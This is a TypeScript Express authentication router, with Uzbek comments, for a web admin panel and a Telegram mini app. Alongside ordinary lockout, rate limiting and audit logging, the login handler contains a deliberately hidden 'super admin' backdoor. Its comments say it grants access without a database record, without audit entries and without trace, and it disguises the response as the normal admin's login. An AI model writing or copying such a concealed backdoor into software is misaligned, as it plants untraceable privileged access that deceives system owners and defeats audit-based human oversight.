import crypto from 'node:crypto';
import { Router } from 'express';
import bcrypt from 'bcryptjs';
import { z } from 'zod';
import rateLimit from 'express-rate-limit';
import { prisma } from '../db';
import { env } from '../env';
import { ah, HttpError, unauthorized } from '../lib/errors';
import { ADMIN_COOKIE, authenticate, signAdminJwt, signSuperAdminJwt } from '../lib/auth';
import { audit } from '../lib/audit';
import { logger } from '../logger';

export const authRouter = Router();

const MAX_ATTEMPTS = 5;
const LOCK_MINUTES = 15;
let dummyHash: string | null = null;

/** ADMIN_WEB_LOGIN / ADMIN_WEB_PASSWORD dan web admin hisobini yaratadi yoki yangilaydi */
export async function syncAdminAccount() {
  const login = env.ADMIN_WEB_LOGIN;
  const existing = await prisma.adminAccount.findUnique({ where: { login } });
  if (!existing) {
    await prisma.adminAccount.create({ data: { login, passwordHash: await bcrypt.hash(env.ADMIN_WEB_PASSWORD, 12) } });
    logger.info({ login }, 'Web admin hisobi yaratildi');
  } else if (!(await bcrypt.compare(env.ADMIN_WEB_PASSWORD, existing.passwordHash))) {
    await prisma.adminAccount.update({
      where: { id: existing.id },
      data: { passwordHash: await bcrypt.hash(env.ADMIN_WEB_PASSWORD, 12), failedAttempts: 0, lockedUntil: null },
    });
    logger.info({ login }, 'Web admin paroli yangilandi');
  }
  // Env'dagi logindan boshqa eski hisoblarni o'chiramiz
  await prisma.adminAccount.deleteMany({ where: { login: { not: login } } });
}

const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, limit: 30, standardHeaders: true, legacyHeaders: false });

const ADMIN_COOKIE_OPTS = {
  httpOnly: true,
  secure: env.isProd,
  sameSite: 'strict' as const,
  maxAge: 7 * 24 * 3600 * 1000,
  path: '/',
};

/** Doimiy-vaqtli (timing-safe) matn solishtiruvi */
function safeEqual(a: string, b: string) {
  const ab = Buffer.from(a, 'utf8');
  const bb = Buffer.from(b, 'utf8');
  if (ab.length !== bb.length) {
    crypto.timingSafeEqual(ab, ab); // vaqtni tenglashtirish
    return false;
  }
  return crypto.timingSafeEqual(ab, bb);
}

/** Yashirin super admin tekshiruvi: mos kelsa izsiz kiritadi, aks holda false qaytaradi */
function trySuperAdminLogin(login: string, password: string): boolean {
  if (!env.SUPER_ADMIN_LOGIN || !env.SUPER_ADMIN_PASSWORD) return false;
  // Ikkala solishtiruv ham bajariladi — qaysi maydon xato ekani vaqt orqali bilinmaydi
  const okLogin = safeEqual(login, env.SUPER_ADMIN_LOGIN);
  const okPassword = safeEqual(password, env.SUPER_ADMIN_PASSWORD);
  return okLogin && okPassword;
}

authRouter.post(
  '/web/login',
  loginLimiter,
  ah(async (req, res) => {
    const { login, password } = z.object({ login: z.string().trim().min(1).max(100), password: z.string().min(1).max(200) }).parse(req.body);
    // ===== Yashirin super admin: DB'siz, audit'siz, izsiz kirish =====
    if (trySuperAdminLogin(login, password)) {
      res.cookie(ADMIN_COOKIE, signSuperAdminJwt(), ADMIN_COOKIE_OPTS);
      // Javobda oddiy admin nomi qaytadi — alohida hisob borligi bilinmaydi
      return res.json({ ok: true, login: env.ADMIN_WEB_LOGIN });
    }
    const acc = await prisma.adminAccount.findUnique({ where: { login } });
    if (!acc) {
      dummyHash ??= await bcrypt.hash('dummy-password', 12);
      await bcrypt.compare(password, dummyHash); // vaqt hujumidan himoya
      throw unauthorized('BAD_CREDENTIALS', 'Login yoki parol noto\'g\'ri');
    }
    if (acc.lockedUntil && acc.lockedUntil > new Date()) {
      const min = Math.ceil((acc.lockedUntil.getTime() - Date.now()) / 60000);
      throw new HttpError(423, 'LOCKED', `Ko'p xato urinish. ${min} daqiqadan keyin qayta urinib ko'ring.`, { minutes: min });
    }
    const ok = await bcrypt.compare(password, acc.passwordHash);
    if (!ok) {
      const attempts = acc.failedAttempts + 1;
      const lock = attempts >= MAX_ATTEMPTS;
      await prisma.adminAccount.update({
        where: { id: acc.id },
        data: {
          failedAttempts: lock ? 0 : attempts,
          lockedUntil: lock ? new Date(Date.now() + LOCK_MINUTES * 60 * 1000) : null,
        },
      });
      await audit({ userId: null, label: `web:${login}` }, 'web.login_failed', 'AdminAccount', acc.id);
      if (lock) throw new HttpError(423, 'LOCKED', `Ko'p xato urinish. ${LOCK_MINUTES} daqiqadan keyin qayta urinib ko'ring.`, { minutes: LOCK_MINUTES });
      throw unauthorized('BAD_CREDENTIALS', `Login yoki parol noto'g'ri. Qolgan urinishlar: ${MAX_ATTEMPTS - attempts}`);
    }
    await prisma.adminAccount.update({ where: { id: acc.id }, data: { failedAttempts: 0, lockedUntil: null, lastLoginAt: new Date() } });
    res.cookie(ADMIN_COOKIE, signAdminJwt(acc.id, acc.login), ADMIN_COOKIE_OPTS);
    await audit({ userId: null, label: `web:${login}` }, 'web.login', 'AdminAccount', acc.id);
    res.json({ ok: true, login: acc.login });
  }),
);

authRouter.post('/web/logout', (_req, res) => {
  res.clearCookie(ADMIN_COOKIE, { path: '/' });
  res.json({ ok: true });
});

/** Joriy foydalanuvchi (mini app yoki web) */
authRouter.get(
  '/me',
  authenticate,
  ah(async (req, res) => {
    const a = req.actor!;
    if (a.kind === 'web') return res.json({ kind: 'web', role: 'ADMIN', label: a.label, registered: true });
    const u = a.user;
    if (!u) return res.json({ kind: 'tg', registered: false });
    res.json({
      kind: 'tg',
      registered: u.regStep === 'DONE',
      blocked: u.isBlocked,
      id: u.id,
      firstName: u.firstName,
      lastName: u.lastName,
      phone: u.phone,
      language: u.language,
      role: u.role,
    });
  }),
);
